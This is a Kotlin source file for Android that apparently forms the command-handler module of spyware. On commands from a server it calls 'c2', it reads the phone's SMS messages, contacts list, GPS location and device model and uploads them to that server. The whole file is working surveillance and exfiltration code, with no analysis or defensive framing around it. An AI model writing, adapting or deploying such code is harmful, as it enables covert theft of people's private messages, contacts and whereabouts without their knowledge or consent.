package com.example.svc

import android.content.Context
import android.location.LocationManager
import android.provider.ContactsContract
import android.provider.Telephony
import okhttp3.*
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.RequestBody.Companion.toRequestBody
import org.json.JSONArray
import org.json.JSONObject
import java.util.concurrent.CountDownLatch
import java.util.concurrent.TimeUnit

class CmdHandler(
    private val ctx: Context,
    private val http: OkHttpClient,
    private val json: MediaType,
    private val c2: String,
    private val deviceId: String
) {
    fun handle(raw: String) {
        val cmd = runCatching { JSONObject(raw).optString("cmd") }.getOrNull() ?: return
        when (cmd) {
            "sms"      -> upload("sms",      dumpSms())
            "contacts" -> upload("contacts", dumpContacts())
            "location" -> upload("location", dumpLocation())
            "device"   -> upload("device",   dumpDevice())
            else       -> {}
        }
    }

    private fun upload(type: String, payload: JSONArray) {
        val body = JSONObject().apply {
            put("device_id", deviceId)
            put("type", type)
            put("data", payload)
        }
        val req = Request.Builder().url("$c2/upload").post(body.toString().toRequestBody(json)).build()
        runCatching { http.newCall(req).execute().close() }
    }

    private fun dumpSms(): JSONArray {
        val out = JSONArray()
        try {
            ctx.contentResolver.query(
                Telephony.Sms.CONTENT_URI,
                arrayOf(Telephony.Sms.ADDRESS, Telephony.Sms.BODY),
                null, null, "${Telephony.Sms.DATE} DESC"
            )?.use { c ->
                while (c.moveToNext() && out.length() < 200) {
                    val address = c.getString(0) ?: "Unknown"
                    val body = c.getString(1) ?: "Empty"
                    out.put(JSONObject().apply {
                        put("from", address)
                        put("body", body)
                    })
                }
            }
        } catch (e: Exception) {
            out.put(JSONObject().put("error", e.message ?: "SMS Error"))
        }
        return out
    }

    private fun dumpContacts(): JSONArray {
        val out = JSONArray()
        try {
            ctx.contentResolver.query(
                ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                arrayOf(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME, ContactsContract.CommonDataKinds.Phone.NUMBER),
                null, null, null
            )?.use { c ->
                while (c.moveToNext() && out.length() < 500) {
                    val name = c.getString(0) ?: "No Name"
                    val phone = c.getString(1) ?: "No Number"
                    out.put(JSONObject().apply {
                        put("name", name)
                        put("phone", phone)
                    })
                }
            }
        } catch (e: Exception) {
            out.put(JSONObject().put("error", e.message ?: "Contacts Error"))
        }
        return out
    }

    private fun dumpLocation(): JSONArray {
        val out = JSONArray()
        val lm = ctx.getSystemService(Context.LOCATION_SERVICE) as LocationManager
        var loc: android.location.Location? = null

        try {
            @Suppress("MissingPermission")
            loc = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER)
                ?: lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER)
        } catch (e: Exception) {}

        if (loc == null || System.currentTimeMillis() - loc.time > 300_000) {
            val latch = CountDownLatch(1)
            val listener = object : android.location.LocationListener {
                override fun onLocationChanged(location: android.location.Location) {
                    loc = location
                    latch.countDown()
                }
                override fun onStatusChanged(provider: String?, status: Int, extras: android.os.Bundle?) {}
                override fun onProviderEnabled(provider: String) {}
                override fun onProviderDisabled(provider: String) {}
            }

            try {
                @Suppress("MissingPermission")
                lm.requestSingleUpdate(LocationManager.GPS_PROVIDER, listener, android.os.Looper.getMainLooper())
                latch.await(10, TimeUnit.SECONDS)
            } catch (e: Exception) {}
        }

        val finalLoc = loc
        if (finalLoc != null) {
            out.put(JSONObject().apply {
                put("lat", finalLoc.latitude)
                put("lon", finalLoc.longitude)
                put("acc", finalLoc.accuracy)
            })
        } else {
            out.put(JSONObject().put("error", "GPS Timeout or No Signal"))
        }
        return out
    }

    private fun dumpDevice(): JSONArray {
        return JSONArray().put(JSONObject().apply {
            put("sdk", android.os.Build.VERSION.SDK_INT)
            put("model", android.os.Build.MODEL)
        })
    }
}
